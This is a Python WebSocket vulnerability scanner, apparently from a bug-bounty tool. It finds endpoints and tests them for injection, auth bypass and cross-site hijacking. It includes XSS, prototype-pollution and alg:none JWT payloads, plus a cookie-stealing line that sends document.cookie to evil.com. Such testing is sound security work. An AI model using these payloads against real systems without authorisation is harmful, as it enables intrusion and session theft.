"""
Bug Bounty Agent - WebSocket Scanner
Detect WebSocket endpoints, test message injection, auth bypass, and CSWSH.

WebSocket vulns are underreported on HackerOne -- easy wins if you find them.
Uses the `websockets` library for real WS connections when available,
falls back to httpx upgrade-header probing otherwise.
"""

import os as _os, sys as _sys
_os.environ.setdefault("PYTHONUTF8", "1")
if _sys.platform == "win32":
    try:
        _sys.stdout.reconfigure(encoding="utf-8", errors="replace")
        _sys.stderr.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass

import asyncio
import json
import logging
import re
import urllib.parse

import httpx

from config import REQUEST_TIMEOUT, USER_AGENTS, MAX_CONCURRENT

logger = logging.getLogger(__name__)

# ── Try importing websockets library ──
try:
    import websockets
    import websockets.asyncio.client as ws_client
    HAS_WEBSOCKETS = True
except ImportError:
    HAS_WEBSOCKETS = False

# ═══════════════════════════════════════════════
# Detection patterns
# ═══════════════════════════════════════════════

WS_PATTERNS = [
    re.compile(r'''(?:new\s+)?WebSocket\s*\(\s*['"](wss?://[^'"]+)['"]''', re.I),
    re.compile(r'''(?:new\s+)?WebSocket\s*\(\s*[`](wss?://[^`]+)[`]''', re.I),
    re.compile(r'''(?:ws_url|wsUrl|websocket_url|socket_url|WS_ENDPOINT)\s*[=:]\s*['"](wss?://[^'"]+)['"]''', re.I),
    re.compile(r'''(wss?://[a-zA-Z0-9._\-]+(?::\d+)?(?:/[a-zA-Z0-9._\-/]*)?)''', re.I),
    re.compile(r'''io\s*\(\s*['"]((?:wss?|https?)://[^'"]+)['"]''', re.I),  # Socket.IO
    re.compile(r'''SockJS\s*\(\s*['"](https?://[^'"]+)['"]''', re.I),       # SockJS
]

UPGRADE_PATHS = [
    "/ws", "/wss", "/websocket", "/socket", "/socket.io/",
    "/sockjs/", "/cable", "/hub", "/signalr", "/signalr/negotiate",
    "/realtime", "/live", "/stream", "/events", "/feed",
    "/chat", "/messaging", "/notifications", "/api/ws",
    "/api/websocket", "/api/v1/ws", "/api/v2/ws",
    "/graphql", "/subscriptions",
]

# ═══════════════════════════════════════════════
# Payloads
# ═══════════════════════════════════════════════

WS_XSS_PAYLOADS = [
    '<script>alert(1)</script>',
    '"><img src=x onerror=alert(1)>',
    '<svg onload=alert(1)>',
    "'-alert(1)-'",
    '{{7*7}}',
    '${7*7}',
    '{"__proto__":{"polluted":true}}',
    '{"constructor":{"prototype":{"polluted":true}}}',
    '<img src=x onerror=fetch("https://evil.com/steal?c="+document.cookie)>',
]

EXPIRED_TOKENS = [
    "",           # No token
    "null",
    "undefined",
    "invalid_token",
    "expired_token_12345",
    "eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxMjM0NTY3ODkwIn0.",  # JWT alg:none
    "guest",
    "anonymous",
]

EVIL_ORIGINS = [
    "https://evil.com",
    "https://attacker.com",
    "null",
]


# ═══════════════════════════════════════════════
# Phase 1: Detection
# ═══════════════════════════════════════════════

async def _detect_ws_from_js(js_content: str, js_url: str) -> list:
    """Extract WebSocket URLs from JavaScript content."""
    ws_urls = []
    seen = set()
    for pattern in WS_PATTERNS:
        for match in pattern.finditer(js_content):
            url = match.group(1) if match.lastindex else match.group(0)
            url = url.strip("'\"` ")
            if url and url not in seen and url.startswith(("ws://", "wss://")):
                seen.add(url)
                ws_urls.append({
                    "url": url,
                    "source": js_url,
                    "detection": "js_analysis",
                })
    return ws_urls


async def _detect_ws_from_headers(domain: str, client: httpx.AsyncClient) -> list:
    """Detect WebSocket endpoints by sending upgrade requests."""
    ws_endpoints = []
    base_urls = [f"https://{domain}", f"http://{domain}"]

    for base in base_urls:
        for path in UPGRADE_PATHS:
            url = f"{base}{path}"
            try:
                resp = await client.get(
                    url,
                    headers={
                        "User-Agent": USER_AGENTS[0],
                        "Connection": "Upgrade",
                        "Upgrade": "websocket",
                        "Sec-WebSocket-Version": "13",
                        "Sec-WebSocket-Key": "dGhlIHNhbXBsZSBub25jZQ==",
                    },
                    timeout=8,
                    follow_redirects=False,
                )
                ws_url = url.replace("https://", "wss://").replace("http://", "ws://")

                if resp.status_code == 101:
                    ws_endpoints.append({
                        "url": ws_url, "source": url,
                        "detection": "upgrade_101", "status": 101,
                    })
                elif resp.status_code == 426:
                    ws_endpoints.append({
                        "url": ws_url, "source": url,
                        "detection": "upgrade_426", "status": 426,
                    })
                elif "upgrade" in resp.headers.get("connection", "").lower():
                    ws_endpoints.append({
                        "url": ws_url, "source": url,
                        "detection": "upgrade_header", "status": resp.status_code,
                    })
            except Exception:
                pass

    return ws_endpoints


async def _detect_socketio(domain: str, client: httpx.AsyncClient) -> list:
    """Detect Socket.IO endpoints via polling transport."""
    ws_endpoints = []
    base_urls = [f"https://{domain}", f"http://{domain}"]
    sio_paths = [
        "/socket.io/?EIO=4&transport=polling",
        "/socket.io/?EIO=3&transport=polling",
        "/socket.io/?transport=polling",
    ]

    for base in base_urls:
        for path in sio_paths:
            url = f"{base}{path}"
            try:
                resp = await client.get(url, headers={"User-Agent": USER_AGENTS[0]}, timeout=8)
                body = resp.content.decode("utf-8", errors="replace")
                if resp.status_code == 200 and ("sid" in body or "0{" in body[:10]):
                    ws_url = f"{base}/socket.io/".replace("https://", "wss://").replace("http://", "ws://")
                    ws_endpoints.append({
                        "url": ws_url, "source": url,
                        "detection": "socketio_polling",
                        "socketio_version": "4" if "EIO=4" in path else "3",
                        "session_data": body[:200],
                    })
                    break
            except Exception:
                pass

    return ws_endpoints


# ═══════════════════════════════════════════════
# Phase 2: Real WebSocket probing (websockets lib)
# ═══════════════════════════════════════════════

async def _ws_connect_and_probe(ws_url: str, extra_headers: dict | None = None, timeout: float = 8) -> dict:
    """
    Try a real WebSocket connection. Returns connection result dict.
    Only works if websockets library is available.
    """
    if not HAS_WEBSOCKETS:
        return {"connected": False, "reason": "websockets library not available"}

    try:
        headers = {"User-Agent": USER_AGENTS[0]}
        if extra_headers:
            headers.update(extra_headers)

        async with asyncio.timeout(timeout):
            async with ws_client.connect(
                ws_url,
                additional_headers=headers,
                open_timeout=timeout,
                close_timeout=3,
            ) as ws:
                # Connected -- try to receive a greeting
                greeting = None
                try:
                    greeting = await asyncio.wait_for(ws.recv(), timeout=3)
                except (asyncio.TimeoutError, Exception):
                    pass
                return {
                    "connected": True,
                    "greeting": str(greeting)[:300] if greeting else None,
                    "subprotocol": ws.subprotocol,
                }
    except asyncio.TimeoutError:
        return {"connected": False, "reason": "timeout"}
    except Exception as e:
        ename = type(e).__name__
        emsg = str(e)[:200]
        # Some rejections are informative
        rejected = "403" in emsg or "401" in emsg or "forbidden" in emsg.lower()
        return {"connected": False, "reason": f"{ename}: {emsg}", "rejected": rejected}


async def _ws_send_payload(ws_url: str, payload: str, timeout: float = 8) -> dict:
    """Send a payload over a real WebSocket connection and capture the response."""
    if not HAS_WEBSOCKETS:
        return {"sent": False, "reason": "no websockets lib"}

    try:
        async with asyncio.timeout(timeout):
            async with ws_client.connect(
                ws_url,
                additional_headers={"User-Agent": USER_AGENTS[0]},
                open_timeout=timeout,
                close_timeout=3,
            ) as ws:
                await ws.send(payload)
                response = None
                try:
                    response = await asyncio.wait_for(ws.recv(), timeout=3)
                except (asyncio.TimeoutError, Exception):
                    pass
                return {
                    "sent": True,
                    "response": str(response)[:500] if response else None,
                }
    except Exception as e:
        return {"sent": False, "reason": f"{type(e).__name__}: {str(e)[:150]}"}


# ═══════════════════════════════════════════════
# Phase 3: Vulnerability tests
# ═══════════════════════════════════════════════

async def _test_message_injection(ws_info: dict) -> list:
    """Test XSS / injection via WebSocket messages."""
    findings = []
    ws_url = ws_info.get("url", "")
    source = ws_info.get("source", "")

    if HAS_WEBSOCKETS:
        # Real WebSocket injection test
        for payload in WS_XSS_PAYLOADS[:6]:
            result = await _ws_send_payload(ws_url, payload, timeout=8)
            if not result.get("sent"):
                continue
            resp = result.get("response", "") or ""

            # Payload reflected back = XSS risk
            if payload in resp:
                findings.append({
                    "type": "WebSocket Message Injection (XSS)",
                    "severity": "high",
                    "location": ws_url,
                    "evidence": (
                        f"Payload reflected in WS response. Sent: {payload[:60]} | "
                        f"Response contains payload verbatim. Source: {source}"
                    ),
                    "payload": payload,
                    "remediation": "Sanitize all WebSocket messages before rendering. Use CSP.",
                    "confidence": 80,
                })
                break

            # JSON processing detected
            if payload.startswith("{") and resp:
                try:
                    json.loads(resp)
                    findings.append({
                        "type": "WebSocket Accepts Arbitrary JSON",
                        "severity": "medium",
                        "location": ws_url,
                        "evidence": (
                            f"WS endpoint processes and responds to arbitrary JSON. "
                            f"Prototype pollution / schema abuse possible."
                        ),
                        "payload": payload,
                        "remediation": "Validate WebSocket message schema. Reject unexpected fields.",
                        "confidence": 65,
                    })
                except (json.JSONDecodeError, ValueError):
                    pass
    else:
        # Fallback: HTTP POST to the WS endpoint URL
        http_url = ws_url.replace("wss://", "https://").replace("ws://", "http://")
        try:
            async with httpx.AsyncClient(verify=False, timeout=10) as client:
                for payload in WS_XSS_PAYLOADS[:5]:
                    try:
                        resp = await client.post(
                            http_url, content=payload,
                            headers={"User-Agent": USER_AGENTS[0], "Content-Type": "text/plain"},
                            timeout=8,
                        )
                        body = resp.content.decode("utf-8", errors="replace")
                        if payload in body:
                            findings.append({
                                "type": "WebSocket Message Injection (XSS)",
                                "severity": "high",
                                "location": ws_url,
                                "evidence": (
                                    f"Payload reflected in WS HTTP endpoint response. Source: {source}"
                                ),
                                "payload": payload,
                                "remediation": "Sanitize all WebSocket messages before rendering.",
                                "confidence": 70,
                            })
                            break
                    except Exception:
                        pass
        except Exception:
            pass

    return findings


async def _test_auth_bypass(ws_info: dict) -> list:
    """Test connecting to WS without valid auth."""
    findings = []
    ws_url = ws_info.get("url", "")

    if HAS_WEBSOCKETS:
        # Real connection attempt without auth
        for token in EXPIRED_TOKENS:
            headers = {}
            if token:
                headers["Authorization"] = f"Bearer {token}"

            result = await _ws_connect_and_probe(ws_url, extra_headers=headers, timeout=8)

            if result.get("connected"):
                auth_desc = "no token" if not token else f"token: {token[:30]}"
                greeting = result.get("greeting", "")
                findings.append({
                    "type": "WebSocket Auth Bypass",
                    "severity": "high",
                    "location": ws_url,
                    "evidence": (
                        f"WebSocket connection succeeded with {auth_desc}. "
                        f"Greeting: {greeting[:100] if greeting else 'none'}. "
                        f"Unauthenticated access to real-time data possible."
                    ),
                    "payload": f"Authorization: Bearer {token}" if token else "No Authorization header",
                    "remediation": "Validate auth tokens on WebSocket handshake. Reject unauthenticated upgrades.",
                    "confidence": 75,
                })
                break
            elif result.get("rejected"):
                # Server properly rejected -- no bypass
                break
    else:
        # Fallback: HTTP upgrade request without auth
        http_url = ws_url.replace("wss://", "https://").replace("ws://", "http://")
        try:
            async with httpx.AsyncClient(verify=False, timeout=10) as client:
                for token in EXPIRED_TOKENS:
                    headers = {
                        "User-Agent": USER_AGENTS[0],
                        "Connection": "Upgrade",
                        "Upgrade": "websocket",
                        "Sec-WebSocket-Version": "13",
                        "Sec-WebSocket-Key": "dGhlIHNhbXBsZSBub25jZQ==",
                    }
                    if token:
                        headers["Authorization"] = f"Bearer {token}"
                    try:
                        resp = await client.get(http_url, headers=headers, timeout=8, follow_redirects=False)
                        if resp.status_code == 101:
                            auth_desc = "no token" if not token else f"token: {token[:30]}"
                            findings.append({
                                "type": "WebSocket Auth Bypass",
                                "severity": "high",
                                "location": ws_url,
                                "evidence": (
                                    f"WS upgrade accepted with {auth_desc}. Status: 101."
                                ),
                                "payload": f"Authorization: Bearer {token}" if token else "No Authorization header",
                                "remediation": "Validate auth tokens on WebSocket handshake.",
                                "confidence": 75,
                            })
                            break
                    except Exception:
                        pass
        except Exception:
            pass

    return findings


async def _test_cswsh(domain: str, ws_info: dict) -> list:
    """
    Test Cross-Site WebSocket Hijacking.
    If the WS endpoint doesn't verify Origin, an attacker page can connect.
    """
    findings = []
    ws_url = ws_info.get("url", "")

    if HAS_WEBSOCKETS:
        for origin in EVIL_ORIGINS:
            result = await _ws_connect_and_probe(
                ws_url,
                extra_headers={"Origin": origin},
                timeout=8,
            )
            if result.get("connected"):
                findings.append({
                    "type": "Cross-Site WebSocket Hijacking (CSWSH)",
                    "severity": "high",
                    "location": ws_url,
                    "evidence": (
                        f"WebSocket connection accepted from Origin: {origin}. "
                        f"An attacker page at {origin} can hijack the WS connection "
                        f"to steal data or perform actions on behalf of the victim."
                    ),
                    "payload": f"Origin: {origin}",
                    "remediation": "Validate Origin header on WS handshake. Reject unknown origins. Use CSRF tokens.",
                    "confidence": 85,
                })
                break
            elif result.get("rejected"):
                break
    else:
        # Fallback: HTTP upgrade with evil Origin
        http_url = ws_url.replace("wss://", "https://").replace("ws://", "http://")
        try:
            async with httpx.AsyncClient(verify=False, timeout=10) as client:
                for origin in EVIL_ORIGINS:
                    headers = {
                        "User-Agent": USER_AGENTS[0],
                        "Connection": "Upgrade",
                        "Upgrade": "websocket",
                        "Sec-WebSocket-Version": "13",
                        "Sec-WebSocket-Key": "dGhlIHNhbXBsZSBub25jZQ==",
                        "Origin": origin,
                    }
                    try:
                        resp = await client.get(http_url, headers=headers, timeout=8, follow_redirects=False)
                        if resp.status_code == 101:
                            findings.append({
                                "type": "Cross-Site WebSocket Hijacking (CSWSH)",
                                "severity": "high",
                                "location": ws_url,
                                "evidence": (
                                    f"WS upgrade accepted from Origin: {origin}. Status: 101."
                                ),
                                "payload": f"Origin: {origin}",
                                "remediation": "Validate Origin header on WS handshake. Reject unknown origins.",
                                "confidence": 80,
                            })
                            break
                        if resp.status_code == 200:
                            acao = resp.headers.get("access-control-allow-origin", "")
                            if origin in acao or acao == "*":
                                findings.append({
                                    "type": "WebSocket CORS Misconfiguration",
                                    "severity": "medium",
                                    "location": ws_url,
                                    "evidence": (
                                        f"WS endpoint reflects evil Origin. ACAO: {acao}."
                                    ),
                                    "payload": f"Origin: {origin}",
                                    "remediation": "Validate Origin header. Don't reflect arbitrary origins.",
                                    "confidence": 75,
                                })
                                break
                    except Exception:
                        pass
        except Exception:
            pass

    return findings


# ═══════════════════════════════════════════════
# Main entry point
# ═══════════════════════════════════════════════

async def scan_websockets(domain: str, endpoints: list = None, js_files: list = None) -> dict:
    """
    Full WebSocket scanning pipeline.

    Args:
        domain:    Target domain
        endpoints: List of discovered endpoint URLs
        js_files:  List of JS file URLs to analyze

    Returns:
        {"findings": [...], "ws_endpoints": [...], "tested": int}
    """
    endpoints = endpoints or []
    js_files = js_files or []

    results = {
        "findings": [],
        "ws_endpoints": [],
        "tested": 0,
    }

    mode = "websockets" if HAS_WEBSOCKETS else "httpx-only"
    print(f"  [WS Scanner] Scanning {domain} (mode={mode})...", flush=True)

    # ── Phase 1: Detect WS endpoints ──
    all_ws = []

    async with httpx.AsyncClient(verify=False, follow_redirects=True, timeout=REQUEST_TIMEOUT) as client:
        # Scan JS files for ws:// / wss:// references
        for js_url in js_files[:30]:
            try:
                resp = await client.get(js_url, headers={"User-Agent": USER_AGENTS[0]}, timeout=15)
                results["tested"] += 1
                content = resp.content.decode("utf-8", errors="replace")
                ws_from_js = await _detect_ws_from_js(content, js_url)
                all_ws.extend(ws_from_js)
            except Exception:
                pass

        # Scan HTML pages for inline WS references
        html_pages = [
            ep for ep in endpoints
            if not ep.endswith((".js", ".css", ".png", ".jpg", ".gif", ".svg", ".woff", ".woff2"))
        ]
        for page_url in html_pages[:10]:
            try:
                resp = await client.get(page_url, headers={"User-Agent": USER_AGENTS[0]}, timeout=10)
                results["tested"] += 1
                content = resp.content.decode("utf-8", errors="replace")
                ws_from_html = await _detect_ws_from_js(content, page_url)
                all_ws.extend(ws_from_html)
            except Exception:
                pass

        # Probe upgrade headers on common paths
        ws_from_headers = await _detect_ws_from_headers(domain, client)
        results["tested"] += len(UPGRADE_PATHS) * 2
        all_ws.extend(ws_from_headers)

        # Detect Socket.IO
        ws_from_sio = await _detect_socketio(domain, client)
        results["tested"] += 6
        all_ws.extend(ws_from_sio)

    # Deduplicate by URL
    seen = set()
    unique_ws = []
    for ws in all_ws:
        ws_url = ws.get("url", "")
        if ws_url and ws_url not in seen:
            seen.add(ws_url)
            unique_ws.append(ws)

    results["ws_endpoints"] = [ws.get("url", "") for ws in unique_ws]
    print(f"  [WS Scanner] Found {len(unique_ws)} WebSocket endpoints", flush=True)

    if not unique_ws:
        results["findings"].append({
            "type": "WebSocket Scan Complete",
            "severity": "info",
            "location": f"https://{domain}",
            "evidence": f"No WebSocket endpoints detected. Checked {results['tested']} URLs.",
            "payload": "",
            "remediation": "N/A",
            "confidence": 95,
        })
        return results

    # ── Phase 2: Test each endpoint ──
    for ws_info in unique_ws:
        ws_url = ws_info.get("url", "")
        print(f"    Testing: {ws_url}", flush=True)

        # Message injection
        inj = await _test_message_injection(ws_info)
        results["findings"].extend(inj)
        results["tested"] += len(WS_XSS_PAYLOADS[:6])

        # Auth bypass
        auth = await _test_auth_bypass(ws_info)
        results["findings"].extend(auth)
        results["tested"] += len(EXPIRED_TOKENS)

        # CSWSH
        cswsh = await _test_cswsh(domain, ws_info)
        results["findings"].extend(cswsh)
        results["tested"] += len(EVIL_ORIGINS)

    # Report discovered endpoints as info
    for ws_info in unique_ws:
        sio_ver = ws_info.get("socketio_version")
        ws_type = f"Socket.IO v{sio_ver}" if sio_ver else "Standard WebSocket"
        results["findings"].append({
            "type": "WebSocket Endpoint Discovered",
            "severity": "info",
            "location": ws_info.get("url", ""),
            "evidence": (
                f"Detected via {ws_info.get('detection', 'unknown')}. "
                f"Source: {ws_info.get('source', 'N/A')}. {ws_type}."
            ),
            "payload": "",
            "remediation": "Ensure WebSocket endpoints have proper authentication and Origin validation.",
            "confidence": 90,
        })

    print(f"  [WS Scanner] Complete: {len(results['findings'])} findings, {results['tested']} tests", flush=True)
    return results
